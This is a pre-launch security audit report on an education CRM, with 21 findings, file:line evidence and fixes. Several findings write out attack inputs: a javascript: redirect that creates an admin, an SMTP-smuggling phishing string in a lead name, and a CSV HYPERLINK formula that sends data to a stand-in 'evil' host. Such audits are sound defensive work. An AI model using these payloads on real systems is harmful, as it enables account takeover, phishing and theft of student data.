# 01 — Security audit (pre-launch), CRM `crm/crm`

Date: 2026-12-03 · Read-only review (no repo changes, no git, no DB, no servers) · Reviewer: application-security pass

**Severity context:** education-first market (Indian universities and ed-tech; many leads are students, some may be minors, so DPDP Act 2023 children's-data rules apply), 10–50 workspaces, up to 500 users, millions of leads, campaigns of 50K+ recipients. Severities are rated against that: anything that leaks or alters student PII across a role or workspace boundary, or lets an outsider send mail as an institution, is High.

**Evidence rule:** every `path:line` below was read during this review. Paths are relative to `crm/crm/`. Items marked *unverified* were not confirmed in code.

## Summary

| Severity | Count | IDs |
|---|---|---|
| Critical | 0 | — |
| High | 7 | SEC-1 … SEC-7 |
| Medium | 10 | SEC-8 … SEC-17 |
| Low | 4 | SEC-18 … SEC-21 (grouped hardening items) |

**Top 10 (fix before selling):**
1. **SEC-1 High:** a role set to "All records" is silently treated as a full tenant admin. It can create admins, manage API keys and integrations, and bypasses every module restriction.
2. **SEC-2 High:** stored XSS on the CRM origin through a form's `redirectUrl` (`javascript:`). Any user, partners included, can edit any form, including the live admissions form.
3. **SEC-3 High:** the hand-written SMTP client allows CR/LF and SMTP-smuggling injection from lead fields entered on public forms. It never uses STARTTLS (passwords go in clear text), and the SMTP host isn't run through the outbound guard.
4. **SEC-4 High:** the unauthenticated public form submit trusts `_context.leadId/opportunityId/activityId/ownerId` and raw payload keys, so anyone can overwrite leads, opportunities and activities.
5. **SEC-5 High:** `/api/exports` skips role, module and admin checks. Any user can export the full audit log and partner list, TEAM users get all payouts and activities, and sending `columns: []` skips the sensitive-field approval.
6. **SEC-6 High:** any rep can build an automation whose webhook step posts every new lead to any URL. The fetch has no guard, no timeout and follows redirects.
7. **SEC-7 High:** the communications provider webhook uses one global secret (also accepted as `?secret=`), compares it with `!==`, and takes the tenant from the query string. A holder can inject events into any workspace and trigger its automations.
8. **SEC-8 Medium:** MFA can be moved to a new authenticator, with fresh backup codes, without the current code or password.
9. **SEC-9 Medium:** a SCIM API key (`users:write`) can change an admin's email and so take over the account through "forgot password".
10. **SEC-10 Medium:** API keys, SMTP and HTTP provider passwords, inbound webhook secrets, external-integration secrets and TOTP seeds are stored in plaintext.

## Prior findings status (docs/UI_UX_ROUND_2_PLAN.md §7.1)

| ID | Status | Evidence (current code) |
|---|---|---|
| S1 shared webhook secret | **FIXED** for inbound leads, case messages and telephony; **same pattern still live in the communications webhook → SEC-7** | `lib/server/inbound-webhooks.ts:98-125` (per-tenant HMAC, `isActive`), `lib/server/telephony-webhook.ts:124-140`, `api/integrations/telephony/webhook/route.ts:15-26`; no `x-webhook-secret` left in `src/` (grep). But `api/communications/webhooks/[channel]/route.ts:9-14` |
| S2 webhook secrets / outbound webhooks for any user | **FIXED** (but "admin" is widened by SEC-1) | `lib/server/integrations-access.ts:8`; `api/integrations/webhooks/route.ts:11,23`; `api/integrations/inbound/settings/route.ts:10`; `.../rotate/route.ts:10` |
| S3 deactivated users keep sessions | **FIXED** | `lib/server/auth.ts:139-151`; `mfa.ts:162` (`revokeAllSessionsForUser`); `scim.ts:271-272`; `password-policy.ts:131-134,225` |
| S4 SSRF guard bypassed | **PARTLY** → SEC-11 (and SEC-3, SEC-6) | guard used in 9 places; still bypassed at `automations-postgres.ts:861-867`, `crm.ts:2400-2408`, `external-integrations-postgres.ts:331`, `marketplace-postgres.ts:1473,1662`, `communications.ts:1078`; no DNS pinning |
| S5 RLS off | **STILL OPEN** → SEC-17 | `lib/db/query.ts:29-31`, `lib/db/pool.ts:15-22`, `deploy/vps/.env.example:77-78` |
| S6 tenant admin approves platform actions | **FIXED** | `lib/server/privileged-actions.ts:183-187,213-217` |
| S7 attachment path traversal | **FIXED** | `lib/storage/file-storage.ts:27-40` (root confinement); `api/case-attachments/[id]/download/route.ts:15-31` (tenant, safe type, attachment disposition) |
| S8 page-visit tracker | **STILL OPEN** → SEC-14 | `api/tracking/page-visit/route.ts:5-13`; `lib/server/crm.ts:1536-1600` |
| S9 limiter fails open when Redis down | **FIXED** (still unlimited when `REDIS_URL` is unset, i.e. dev) | `lib/server/rate-limit.ts:55-71,85-87,114-116` |
| S10 bootstrap reopen/race | **FIXED** | `api/auth/bootstrap/route.ts:11-26`; `auth-admin-postgres.ts:213-218` (advisory lock and re-check) |
| S11 impersonation powers | **FIXED** (credential, user, role, session and API-key areas read-only; inactive and platform-admin targets refused per plan, not re-read) | `lib/server/auth.ts:222-248`; `api/platform-admin/impersonate/route.ts:9-21`; `sessions.ts:65` (4 h) |
| S12 login user enumeration timing | **FIXED** | `api/auth/login/route.ts:61-65,119-120,140-141` |
| S13 cron secret in URL / non-constant compare | **FIXED** | `lib/server/cron-auth.ts:5-10`; e.g. `api/tasks/process-reminders/route.ts:8-10` |
| S14 disabled inbound webhook still works | **FIXED** (duplicate-event check only with `Idempotency-Key`) | `inbound-webhooks.ts:113`, `:165-171` |
| S15 CSP `unsafe-inline` | **STILL OPEN** (makes SEC-2 exploitable) | `next.config.ts:22,42`; `deploy/vps/caddy/Caddyfile:39,44` |
| S16 LIKE escaping | **PARTLY** → SEC-20 | escaped `crm.ts:556`, `tasks-postgres.ts:169`, `cases-postgres.ts:226`, `query-filters.ts:241-247`; not escaped `leads-postgres.ts:314`, `exports.ts:271,677` |
| S17 unsubscribe shows full address | **FIXED** | `api/public/unsubscribe/[outboxId]/route.ts:27` |
| S18 partner invoice filename header | **FIXED** | `api/public/partner-invoices/[id]/download/route.ts:17` |
| S19 JWT_SECRET fallbacks; tokens without sid | **FIXED** | `signed-urls.ts:12-16`; `secret-encryption.ts:20-25`; `auth.ts:149` |
| S20 first X-Forwarded-For trusted | **PARTLY**: code unchanged; safe only because Caddy is the sole ingress (only Caddy publishes ports, `deploy/vps/docker-compose.yml:268-270`) and Caddy ≥2.5 overwrites XFF from untrusted clients (Caddy behaviour, not verified on the server). Adding a CDN or load balancer later breaks every rate limit and API-key IP allowlist | `lib/server/rate-limit.ts:144-150` |
| S21 dependency advisories | **FIXED** for `crm/package-lock.json`: next 16.4.6, nodemailer 10.2.1, sharp 0.35.5, jsonwebtoken 9.0.3, uuid 11.1.1, fflate 0.8.3. CI audits at `high` (`.github/workflows/ci.yml:261`). Note: `npm audit` run inside `crm/` reads the outer workspace lockfile and reports stale outer packages; see SEC-20 | lockfile inspection |

## Findings (most severe first)

#### SEC-1 · High · "All Records" role silently makes a user a full tenant admin (privilege escalation)
- Evidence: `src/lib/repositories/auth-admin-postgres.ts:345` — `isTenantAdmin: rolePermissions?.recordAccess === "ALL" || rolePermissions?.modules?.admin === "full"`. `src/lib/server/auth.ts:293-300` `requireTenantAdmin` trusts `isTenantAdmin`; `auth.ts:252-253` skips all role module checks when `isTenantAdmin`. The role editor presents "All Records — Can see all organization data" (`src/app/dashboard/settings/access/roles/role-dialog.tsx:87-91`) as a data-visibility choice. `POST /api/users` (`src/app/api/users/route.ts:24-46`) is gated only by `requireTenantAdmin` and lets the caller pick any tenant role.
- Impact: any role given "All records" (typical for admissions heads, sales managers, analysts, auditors) can create users with the Tenant Admin role, change roles, issue API keys, read integration settings, and bypasses every module restriction (`none`/`read`). In an education workspace a counselling supervisor becomes a full admin with export rights over all student data.
- Fix: separate "is admin" from record scope: `isTenantAdmin = modules.admin === "full"` only (or an explicit `isAdmin` flag); audit the 74 files that read `isTenantAdmin` and the SQL copies in `module-emergency.ts:89`, `module-entitlements.ts:224`, `module-health.ts:336`, `usage-limits.ts:220`, `crm.ts:1226`, `inbuilt-reports.ts:66`. Migration to flag existing roles that relied on it.
- Effort: M.

#### SEC-2 · High · Stored XSS on the CRM origin via a form's `redirectUrl` (`javascript:` URL)
- Evidence: `src/lib/repositories/forms-postgres.ts:334` stores `config.redirectUrl` with no validation; `src/components/forms/public-form-renderer.tsx:246-249` does `window.location.href = config.redirectUrl` after a successful submit. Public forms are served from the CRM's own origin (`/f/*`, `/public-form/*`, same Caddy site block `deploy/vps/caddy/Caddyfile:10,38-39`), and both CSPs allow `'unsafe-inline'` scripts (`next.config.ts:22,42`; Caddyfile `:39,44`), which permits `javascript:` navigations. The Forms module is "allowed" for any role that doesn't explicitly set it (`src/lib/module-access.ts:9-10,81-82`).
- Exploit: a sales rep creates/edits a form with redirect `javascript:fetch('/api/users',{method:'POST',headers:{'content-type':'application/json'},body:JSON.stringify({...admin role...})})`, then asks an admin to "test the new admissions form". After submitting, the script runs on the CRM origin with the admin's cookie (same-origin, `Sec-Fetch-Site: same-origin`, so the CSRF guard passes) → new admin account, mass export, API key creation. Also usable as an open redirect for phishing from the institution's trusted link.
- Aggravating: any signed-in user — partners included — can edit ANY form in the workspace, not just their own: `api/forms/[id]/route.ts:12,28` use `requireCurrentUser` only, and `updateFormForTenant` (`forms-postgres.ts:321-345`) checks tenant but not creator/admin (unlike archive/restore/delete, `:484-519`, which call `assertCreatorOrAdmin`). A rep or external partner can therefore rewrite the institution's live admissions form: point its redirect at a fake fee-payment page (every applicant is sent there), switch `duplicateAction` to UPDATE (enabling SEC-4), lower `rateLimit`, or inject CSS.
- Fix: validate `redirectUrl` server-side (`https:` only, optionally an allowlist of the tenant's domains) and check again in the renderer (`new URL(u).protocol === 'https:'`); serve public forms from a separate cookieless origin (e.g. `forms.<domain>`); move to a nonce CSP (S15).
- Effort: S (validation) / M (separate origin).

#### SEC-3 · High · Hand-written SMTP client: CRLF/SMTP-smuggling injection from lead data, no dot-stuffing, credentials over plaintext, unguarded host
- Evidence: `src/lib/server/communications.ts:1067-1131` (`sendSmtpEmail`): `RCPT TO:<${message.recipient}>` (`:1111`), and the whole message written in one line `From: ...\r\nTo: ${message.recipient}\r\nSubject: ${message.subject}\r\n...\r\n\r\n${message.body}\r\n.` (`:1115`) with no CR/LF stripping of recipient/subject and no dot-stuffing of the body. Bodies/subjects are templates filled with lead values by `renderTemplate` (`communications.ts:147-153`) — raw `String(value)` — and campaign tokens come straight from the lead row (`marketing-communications.ts:84-96`, used at `:497-507`: `name`, `company`, `source`, …), which public forms / inbound webhooks / imports populate.
  - `net.connect(port, host)` for non-465 ports (`:1078`) never issues STARTTLS, then sends `AUTH PLAIN` (`:1124-1126`) → the tenant's SMTP password goes over the network in clear text on port 587/25.
  - `host`/`port` are tenant-supplied and never pass `assertSafeOutboundUrl` (contrast `sendGenericHttp` `:1050`), so the worker can be pointed at internal hosts (`postgres:5432`, `redis:6379`, `ml-service`, 169.254.169.254) — a port-scan / banner oracle via `SMTP_TIMEOUT` vs. other errors.
- Exploit: a prospective "student" submits a public enquiry form with name `Ravi\r\n.\r\nMAIL FROM:<registrar@university.edu>\r\nRCPT TO:<anyone@victim.com>\r\nDATA\r\nSubject: Fee payment link\r\n\r\nPay at https://evil…\r\n.` — when the next campaign or automation email using `{{name}}` goes to that lead, the injected transaction is sent through the university's own authenticated relay (SPF/DKIM-valid phishing, on the institution's reputation). Any body line beginning with "." also silently corrupts mail. Subject tokens allow header injection (e.g. fake `Content-Type`).
- Fix: replace with `nodemailer` (already a dependency in `system-email.ts`) with `requireTLS: true` for non-465; reject CR/LF in recipient/subject/token values; validate recipient with a strict email parser; run SMTP host/port through the outbound guard (block private ranges and non-SMTP ports).
- Effort: S–M.

#### SEC-4 · High · Unauthenticated public form endpoint trusts caller-supplied `_context` ids and raw payload keys → tamper with any lead/opportunity/activity in the tenant
- Evidence: `src/lib/repositories/forms-postgres.ts:571-734` (`submitPublicForm`, reached from `src/app/api/public/forms/[identifier]/submit/route.ts:9-13` with no auth): `leadId = context.leadId` from the request body (`:600`); when the form's duplicate action is UPDATE, the lead is overwritten with raw payload `name/email/phone/company/source/status` (`:597` — `leadData = { ...payload, ...moduleData.lead }`, `:640-654`, so keys need not be form fields); `context.opportunityId` → `upsertOpportunityFromFormModule` updates `title/amount/expectedCloseDate/priority/stageId/opportunityTypeId` of that opportunity (`:787-794`); `context.activityId` → updates that activity (`:859-874`); `context.ownerId` → task owner (`:694`). Only a tenant filter applies; no check that the record belongs to the lead or that the caller may edit it. Without any id, an attacker who knows a student's email can overwrite that lead (email match, `:601-608`) on UPDATE-mode forms.
- Impact: anyone with a record UUID (ex-employees, partners, anything that leaked an id, e.g. the page-visit tracker that returned lead ids, S8) can, without signing in, change a lead's email/phone (redirecting all future communication and calls), its status, an opportunity's amount/stage (corrupting forecasts and partner commissions), and attach submissions/tasks to arbitrary records.
- Fix: never accept record ids from the public endpoint; contextual (in-CRM) form fills must go through an authenticated route that checks record access; for public UPDATE mode, only update fields that are on the form and never `status`/`source`; require email-ownership proof before overwriting an existing lead.
- Effort: M.

#### SEC-5 · High · Exports bypass role/module and admin restrictions (audit log, partners, payouts, activities; sensitive-field approval bypass)
- Evidence: `src/app/api/exports/route.ts:16-21` — any signed-in user (partners included) may POST; `/api/exports` is not in any module prefix (`src/lib/module-access.ts:24-48`), so `leads: none` etc. is not applied. `src/lib/server/exports.ts:109-112` `ownerScoped` = partner or `OWN` only.
  - `AUDIT_LOGS` (`exports.ts:624-653`): only a tenant clause — the full workspace audit trail (user names/emails, actions, entity ids) for any user, whereas the screen/API restricts non-admins to their own entries (`crm.ts:526-532`).
  - `PARTNERS` (`exports.ts:575-591`): no scope at all — every partner login's name and email to any user, including partner users.
  - `PAYOUTS` (`exports.ts:593-622`): TEAM-level users get every payout in the workspace.
  - `ACTIVITIES` (`exports.ts:474-514`): TEAM-level users get every activity (notes, outcomes) workspace-wide; OWN users are limited by `createdBy`, not by record access.
  - Sensitive-field approval (`exports.ts:803-804`, `766-775`) only looks at the caller-supplied `columns`; the LEADS query always returns email/phone and appends every custom field (`exports.ts:403-421`), so sending `columns: []` skips the approval gate entirely.
- Impact: a counsellor, a partner (external agent) or a TEAM manager can bulk-download data their role is not meant to see — up to 25,000 rows × 10 exports/hour. In an education CRM this is the main student-PII exfiltration path and defeats the "approval for sensitive exports" control.
- Fix: per-module permission + admin checks in `createExportRequestForUser` (AUDIT_LOGS/PARTNERS/PAYOUTS admin-only or payouts-module); reuse `applyRecordScopeClause` for ACTIVITIES (via parent lead/opportunity) and PAYOUTS; compute sensitive columns from the columns that will actually be emitted, not from input.
- Effort: M.

#### SEC-6 · High · Any rep can build an automation whose webhook step ships every new lead to any URL (unguarded fetch; data exfiltration + blind SSRF)
- Evidence: `src/app/api/automation-v2/route.ts:19-24` — `requireInternalUser` only; the `automations` module is "allowed" unless a role explicitly sets it (`src/lib/module-access.ts:9-10,81-82`); no admin/approval in `automations-postgres.ts` (only `assertCreatorOrAdmin` for edit/archive, `:21-22`). Execution: `automations-postgres.ts:861-867` — `await fetch(String(nodeData.url), { method: nodeData.method, body: JSON.stringify({ entityType, entityId, record }) })` with no `assertSafeOutboundUrl`, no timeout, default redirect following.
- Impact: a departing counsellor sets "on LEAD_CREATED → webhook https://attacker/collect" and silently receives every new student enquiry (name, email, phone, custom fields) forever, bypassing export throttling/approval and audit. The same step can hit internal services (`http://ml-service:8000`, `http://voice-bot:8765`, 169.254.169.254) and, lacking a timeout, can hang worker slots (one tenant stalling automation processing for all).
- Fix: run the step through the shared guard (+ `redirect: "manual"`, 10 s timeout, response size cap); restrict webhook/`call_app_action` steps to admins or integrations-full; require admin approval to activate automations that send data off-platform; log each outbound destination.
- Effort: S.

#### SEC-7 · High · Communications provider webhook still uses one global shared secret (S1 pattern not fixed here), accepts it in the URL, non-constant-time, tenant from query → cross-tenant event injection that fires automations
- Evidence: `src/app/api/communications/webhooks/[channel]/route.ts:9-24` — `tenantId` from `?tenantId=`, secret from header **or `?secret=`**, compared with `!==`, against the single env `COMMUNICATIONS_WEBHOOK_SECRET` (`deploy/vps/.env.example:94`). The path is CSRF-exempt (`src/proxy.ts:21`). `recordProviderWebhookEvent` → `recordDeliveryEvent` (`src/lib/server/communications.ts:1469-1482`, `1163-1221`) inserts the event, updates message activities, runs `runAutomationsForEvent(systemUser, "COMMUNICATION_<eventType>", entityType, entityId, …)` and refreshes next-best-actions for the supplied `entityType`/`entityId`.
- Impact: the secret has to be pasted into every email/SMS/WhatsApp provider's webhook URL for every tenant (as `?secret=`, so it also lands in provider dashboards, proxy logs and Caddy access logs). Anyone holding it can write fake delivery/bounce/reply events into ANY workspace and trigger that workspace's automations (which can send messages, call webhooks, change records) on arbitrary record ids. Fake "REPLIED"/"CLICKED" events also poison lead scoring.
- Fix: per-tenant (or per-provider-config) webhook secrets in the path, provider-native signature verification (SendGrid/Twilio/Meta signatures), header-only, `timingSafeEqual`, timestamp/replay check; derive tenant from the secret, never from the query; don't let callers choose `entityType/entityId` (resolve from `providerMessageId` → outbox row).
- Effort: M.

#### SEC-8 · Medium · MFA can be re-bound without proving the current factor (enroll/start overwrites an active secret)
- Evidence: `src/app/api/mfa/enroll/start/route.ts:9-13` (no check that MFA is already enabled, no re-auth); `src/lib/server/mfa.ts:70-75` `update "User" set "mfaSecret" = $1` regardless of `mfaEnabled`; `confirmMfaEnrollment` (`mfa.ts:78-97`) then issues fresh backup codes and deletes the old ones, again without the old code or password.
- Impact: anyone holding a session (stolen cookie, XSS, shared/unlocked PC in a counselling centre, an impersonating platform admin is blocked only because `/api/mfa/` is in the impersonation read-only list) can silently move the victim's 2FA to their own authenticator and get new backup codes; the legitimate user is locked out (their app now produces wrong codes while `mfaEnabled` stays true). Combined with a phished password this makes MFA persistently attacker-controlled. No session revocation or notification occurs.
- Fix: refuse `enroll/start` when `mfaEnabled` (require disable with a valid code first), or store the pending secret separately; require current password (or current TOTP) for enroll/confirm/regenerate; revoke other sessions and email the user on MFA changes.
- Effort: S.

#### SEC-9 · Medium · SCIM / `users`-scoped API key can take over any account, including tenant admins
- Evidence: `src/lib/server/scim.ts:247-264` (`patchScimUser`) and `:211-231` (`applyScimUserPatch`) change `email` of any user in the tenant (`update "User" set email = …` `:226-229`) and roles by name (`resolveScimRoleId` `:164-172`, e.g. `roles:[{value:"Tenant Admin"}]`); `createScimUser` (`:182-209`) creates users with any role. Password login is the only login and "Forgot password" mails a reset link to the stored email (`password-policy.ts:171-205`). SCIM auth is an ordinary API key with `users: read/write` (`scim-http.ts:39-47`).
- Exploit: whoever holds the IdP/SCIM key (an integration vendor, a leaked CI secret) PATCHes the tenant admin's `userName` to their own mailbox, requests a reset, and signs in as the admin (MFA still applies only if the admin enabled it — it is optional by default). Or provisions a new user with role "Tenant Admin" and resets its password.
- Fix: forbid SCIM email changes for users with admin roles (or require re-verification of the new address and notify the old one); restrict assignable SCIM roles to an admin-configured allowlist; revoke sessions + reset MFA trust on email change; treat `users:write` keys as admin-equivalent in the UI (warning + approval).
- Effort: S–M.

#### SEC-10 · Medium · Most integration secrets stored in plaintext at rest
- Evidence: `src/lib/server/secret-encryption.ts:3-7` states ApiKey.secret, ExternalIntegration.secretConfig and the inbound-webhook secret are plaintext; `api-keys-postgres.ts:74-87` inserts the raw API-key `secret` and `matchesSecret` compares it directly (`:216-222`); `inbound-webhooks.ts:28-41` stores `currentSecret` in `IntegrationSetting.config`; `communications.ts:174-196` stores SMTP/HTTP-provider passwords and headers in `CommunicationProviderConfig."secretConfig"` as plain JSONB; `mfa.ts:72` stores TOTP seeds raw. (Encrypted: Plivo token, voice/AI provider keys, marketplace app secrets.)
- Impact: one DB dump, backup leak, read-only SQL bug or over-privileged support query exposes every tenant's API keys (full API access incl. SCIM user admin), SMTP passwords (send as the institution) and 2FA seeds.
- Fix: API keys → store `sha256(secret)` for bearer mode and an encrypted copy only if HMAC mode is kept; encrypt `secretConfig`, inbound secrets and `mfaSecret` with `encryptSecretAtRest`; one-off re-encrypt migration; add a key-version prefix (already `v1`).
- Effort: M.

#### SEC-11 · Medium · SSRF guard still bypassed (prior S4 — PARTLY fixed) and not DNS-rebinding safe
- Guarded now: outbound webhooks (`webhook-outbox.ts:150,284`), generic HTTP comms (`communications.ts:1051`), AI endpoint (`ai-assistant.ts:184`), voice providers (`voice-providers.ts:131,220,317`), voice-bot knowledge pages incl. each redirect (`voice-bot-knowledge.ts:213-224`), marketplace sync/events/diagnostics (`marketplace-sync.ts:148`, `marketplace-events.ts:148`, `marketplace-diagnostics.ts:45`).
- Still unguarded: automation webhook step (SEC-6); click-to-call custom provider `crm.ts:2324,2400-2408` (URL from telephony settings with `@LeadName`/phone substitution, redirects followed, **response body (2,000 chars) returned** — a read oracle for anyone with integrations-full/admin); external-integration push `external-integrations-postgres.ts:222-230,331-340` (response stored/parsed); marketplace app action and report webhooks `marketplace-postgres.ts:1473,1662` (response body stored in run history); tenant SMTP host/port `communications.ts:1078` (SEC-3).
- `assertSafeOutboundUrl` resolves DNS then `fetch` resolves again (`outbound-request-guard.ts:114-120`) — a rebinding hostname passes the check and connects to 127.0.0.1/172.x on the second lookup. IPv4-mapped IPv6 only matched in dotted form (`:73`).
- Fix: one `safeFetch()` that resolves once and connects to the vetted IP (undici `Agent` with `connect.lookup`), `redirect: "manual"` with per-hop re-check, timeouts and size caps; use it everywhere above; lint rule banning bare `fetch` in `src/lib/server|repositories`.
- Effort: M.

#### SEC-12 · Medium · MFA is optional by default, including for platform admins; tenant "IP restriction" settings are never enforced
- Evidence: `src/lib/server/security-policy.ts:68-74` defaults `enableTwoFactor: false`, `mfaEnforcementMode: "OPTIONAL"`, `enforceIpRestrictions: false`; login applies the global policy to platform admins (`api/auth/login/route.ts:210-225`) with no special rule. `allowedIpRanges`/`blockedIpRanges`/`enforceIpRestrictions` are stored and editable but no code outside `security-policy.ts` reads them (grep of `src/lib`, `src/app/api`).
- Impact: platform admins can impersonate any user and suspend workspaces (`api/platform-admin/impersonate/route.ts`) — a phished platform-admin password is a cross-tenant breach. Customers who turn on "IP restrictions" believe access is limited when it is not.
- Fix: require MFA for every PlatformAdmin (block login until enrolled); enforce IP ranges in `resolveUserFromPayload`/login or remove the setting from the UI.
- Effort: S.

#### SEC-13 · Medium · Public form abuse controls: per-form (not per-IP) limit lets one person shut a form; no CAPTCHA; `spamProtection` setting never enforced; full form row (draft, owner ids) exposed
- Evidence: `forms-postgres.ts:581-587` — one bucket `form-submit:${form.id}`, default 10 per hour, shared by every visitor; `spamScore: 0` hard-coded (`:713`); `spamProtection` is stored (`:335`) but never read in `submitPublicForm`; each submission runs distribution, automations and `queueEnquiryCall` (`:636-639`, `:733`) — i.e. an AI voice-bot call to the submitted phone number. `GET /api/public/forms/[identifier]` returns `FORM_COLUMNS` incl. `draft`, `defaultOwnerId`, `createdBy` (`forms-postgres.ts:20`, `route.ts:11-13`).
- Impact: 10 junk posts/hour blocks every genuine applicant on an admissions form during peak season (silent lead loss); bots can fill the CRM and make the platform's voice bot phone arbitrary numbers (cost + harassment; see SEC-21); unpublished draft questions leak.
- Fix: per-IP + per-form limits with a higher form ceiling; Turnstile/hCaptcha + honeypot, enforced when `spamProtection` is on; dedupe/cap voice-bot calls per phone number per day; return only the published public shape.
- Effort: M.

#### SEC-14 · Medium · Website page-visit tracker (prior S8) — still open
- Evidence: `src/app/api/tracking/page-visit/route.ts:5-13` (no auth, no rate limit, raw `tenantId`); `src/lib/server/crm.ts:1536-1600` matches by `email` or `leadId`, returns `{ tracked, activityId, leadId }` (`:1600`) vs `NO_MATCHING_LEAD` (`:1554`), and writes an activity with caller-supplied `title`/`url`/`referrer` text of unbounded length (`:1570-1579`).
- Impact: email→lead-id oracle per tenant (student enumeration; and the returned id feeds SEC-4's tampering); unlimited fake "website visit" activities and attribution touches (score/attribution poisoning, DB growth). Still blocked for real browsers by the CSRF guard (`/api/tracking` is not exempt in `src/proxy.ts:21-26`), so the feature only works for scripts — i.e. only for attackers.
- Fix: per-site public key instead of tenant id, constant `{ok:true}` response, IP rate limit, length caps, deliberate CSRF exemption.
- Effort: S.

#### SEC-15 · Medium · CSV formula injection in the main export pipeline
- Evidence: `src/lib/server/exports.ts:114-118` `csvValue` only quotes; no neutralisation of cells starting with `= + - @ \t \r` (contrast `payouts.ts:853`, `partner-invoices.ts:513` which do). Lead names/companies come from public forms and inbound webhooks.
- Impact: an enquiry named `=HYPERLINK("https://evil/?d="&A2&B2,"Open")` or a DDE payload executes/exfiltrates when an admissions officer opens the export in Excel.
- Fix: reuse the payouts neutraliser in `csvValue` (and XLSX string cells); apply to custom-report and form-submission CSVs.
- Effort: S.

#### SEC-16 · Medium · Global search / exports ignore TEAM scope for tasks & activities; scheduled reports can be emailed to any outside address
- Evidence: global search applies a task filter only for `OWN` (`src/lib/server/crm.ts:2514`), so TEAM users search all tasks; activities export same gap (SEC-5). Report schedules accept arbitrary recipient addresses (`report-schedules-postgres.ts:86-87,275-276`) and the delivered file is downloadable by bare delivery id with no sign-in (`api/public/report-deliveries/[deliveryId]/download/route.ts:9-18`, `report-schedules-postgres.ts:464-491`) until the export expires.
- Impact: a recurring off-platform copy of report data that bypasses export approval; any forwarded email is a standing download link.
- Fix: restrict recipients to workspace users or an admin-approved domain list; signed, short-lived links with sign-in for internal recipients.
- Effort: S.

#### SEC-17 · Medium · Workspace isolation still relies only on application code (prior S5 — still open)
- Evidence: RLS wrapper is opt-in, `ENFORCE_TENANT_RLS === "true"` (`src/lib/db/query.ts:29-31`); the restricted pool falls back to the owner connection when `TENANT_DATABASE_URL` is unset (`src/lib/db/pool.ts:15-22`); both are commented out in the production template (`deploy/vps/.env.example:77-78`).
- Impact: every one of ~660 routes must remember its own `"tenantId" =` filter; the sample in this review found them consistently present, but the public endpoints (SEC-4, SEC-14) show how easily trust boundaries slip. With students' data from many institutions in one database, one missed filter is a cross-institution breach.
- Fix: as planned in §8 (wave 7): provision the non-owner role, run the full smoke suite with RLS on in staging, then enable in production.
- Effort: L.

#### SEC-18 · Low · TOTP secrets stored in plaintext; TOTP codes replayable; backup-code consumption racy
- Evidence: `mfa.ts:72` writes the raw base32 secret into `User."mfaSecret"` (not via `secret-encryption.ts`); `totp.ts:85-95` accepts any code in a ±1 step window with no "last used step" record; `mfa.ts:115-124` selects unused backup codes then `update ... where id = $2` without `and used = false` (two parallel requests can both succeed with one code).
- Impact: a DB dump/backup leak (backups are not encrypted by default per prior O3) gives the second factor for every user; a shoulder-surfed/phished code can be reused within ~90 s.
- Fix: encrypt `mfaSecret` with the existing AES helper; store last accepted time-step per user and reject reuse; `update ... set used=true where id=$1 and used=false returning id`.
- Effort: S.

#### SEC-19 · Low · Login/password-reset hardening gaps
- Account lockout is keyed only by user id (`src/app/api/auth/login/route.ts:108-117`), so anyone can lock any known user out for the policy window (5 bad passwords) — expected trade-off, but there is no CAPTCHA/step-up alternative; the extra `login:email` limiter (5/15 min, `route.ts:90`) counts successful attempts too.
- Failed logins log the email to stdout (`route.ts:121-126,142-146,163-167`) — PII in logs.
- Reset token use is check-then-update (`password-policy.ts:208-221`): two concurrent requests can both set a password with one token. MFA-pending (`auth.ts:48-50`) and password-change tokens are not single-use within their 5 minutes.
- `AUTH_DEBUG=true` in production returns user ids/emails in 401 bodies (`route.ts:16-18,128-135`); make sure it is never set (unverified on server).
- Fix: atomic `update ... where "usedAt" is null returning`; add `jti` + one-time use to pending tokens; drop emails from logs.
- Effort: S.

#### SEC-20 · Low · Assorted hardening
- LIKE wildcards unescaped (prior S16 partly open): `leads-postgres.ts:314` (`%${term}%`), `exports.ts:271`, `exports.ts:677`. Escaped elsewhere (`crm.ts:556`, `tasks-postgres.ts:169`, `cases-postgres.ts:226`, `query-filters.ts:241-247`).
- `ml-service` compares `X-Internal-Auth` with `!=` (`ml-service/app/main.py:13`) — not constant time (internal network only).
- `ml-service/requirements.txt` pins top-level only (torch/transformers/starlette float); voice-bot is fully pinned.
- No malware scanning: `scanFileForThreats` is a stub (`src/lib/storage/file-storage.ts:46-53`) while applicants/partners upload documents.
- Public form GET returns the full row incl. unpublished `draft`, `createdBy`, `defaultOwnerId` (`forms-postgres.ts:20,534-552`).
- Sign-in failures log the email to stdout (`api/auth/login/route.ts:121-126`).
- API-key signed mode and inbound webhooks accept replays within 5 minutes (no nonce) (`api-keys-postgres.ts:291-297`, `inbound-webhooks.ts:104-110`).
- Caddy and Next both emit CSP / X-Frame-Options (`Caddyfile:39-45`, `next.config.ts:86-91`); two CSP headers are intersected by browsers — harmless but confusing; keep one source of truth.
- `npm audit` run inside `crm/` resolves the OUTER workspace lockfile (`../package-lock.json`, which still carries an extraneous `next@16.1.6`/`nodemailer@10.0.13`) — easy to misread; CI correctly audits `crm/package-lock.json` (`.github/workflows/ci.yml:261`).
- Local `crm/.env` (gitignored by `.gitignore:49-51`, excluded from the image by `.dockerignore`) contains real-looking values for `SUPABASE_DATABASE_URL` (line 31) and `ZEPTOMAIL_API_KEY` (line 70). Not committed per ignore rules (git history not checked — no git commands run); rotate them if this machine/folder is shared or was ever zipped into the audit bundles.

#### SEC-21 · Low · AI / voice cost and prompt-injection exposure (mostly BYOK)
- AI assistant and voice bots use the tenant's own provider keys with tenant budgets (`ai-assistant.ts:278-284,343-351`; voice providers "Add a Claude key in Providers", `voice-bot-route.ts:62-66`), so a user mainly burns their own workspace's money. Assistant has no tool/action calls (chat completions only; NL-report output is validated against an allowlisted schema and run through `executeReportQueryForTenant`, `ai-assistant.ts:866-892`). Public-form enquiries can trigger voice-bot calls only when the bot's `enquiryCalls.sources` includes the lead source (`voice-bot-calls.ts:1079-1091`) and bot daily limits apply — keep a per-phone-number daily cap.

## Verified good (read during this review)

- **Tokens and sessions:** MFA-pending and password-change JWTs are refused as sessions (`lib/server/auth.ts:99-105`). Every request re-validates the user row, tenant suspension, deletion and status, and the session row (revocation, idle and absolute timeout) (`auth.ts:132-152`, `sessions.ts:114-129`). Concurrent-session cap (`sessions.ts:88-102`). Logout revokes the server-side session (`api/auth/logout/route.ts:9-13`).
- **Cookies:** the `token` cookie is HttpOnly, SameSite=Lax and Secure in production, and never appears in a response body (`api/auth/login/route.ts:247-266`, `api/auth/mfa/verify/route.ts:82-99`).
